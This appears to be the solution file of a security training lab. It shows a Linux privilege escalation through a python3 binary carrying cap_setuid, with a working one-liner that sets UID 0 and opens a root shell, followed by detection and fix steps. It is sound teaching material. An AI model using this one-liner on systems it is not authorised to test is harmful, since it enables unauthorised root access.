# Lab 04 — Solution

> Spoilers. Try [guide.md](guide.md) first.

## Walkthrough

```bash
# 1. Enumerate file capabilities
getcap -r / 2>/dev/null
# /opt/lab/04-capabilities-privesc/python3 cap_setuid=ep

# 2. The interpreter can set its UID to 0, then launch a root shell.
/opt/lab/04-capabilities-privesc/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# 3. You are now root
id        # uid=0(root)
cat /opt/lab/04-capabilities-privesc/flag.txt
# RUCR{cap_setuid_python_is_dangerous}
```

## Why it works

`cap_setuid=ep` means the binary is permitted (and has effective) the ability to
call `setuid()`. Python's `os.setuid(0)` switches the real/effective UID to root;
`os.system("/bin/bash")` then gives an interactive root shell. No kernel bug,
no password — the capability alone is enough.

## Detection

- `getcap -r /` during an audit reveals the unexpected capability.
- `auditd` on `execve`/`setuid` would show the interpreter changing UID to 0.

## Fix

```bash
sudo setcap -r /opt/lab/04-capabilities-privesc/python3   # remove the capability
```
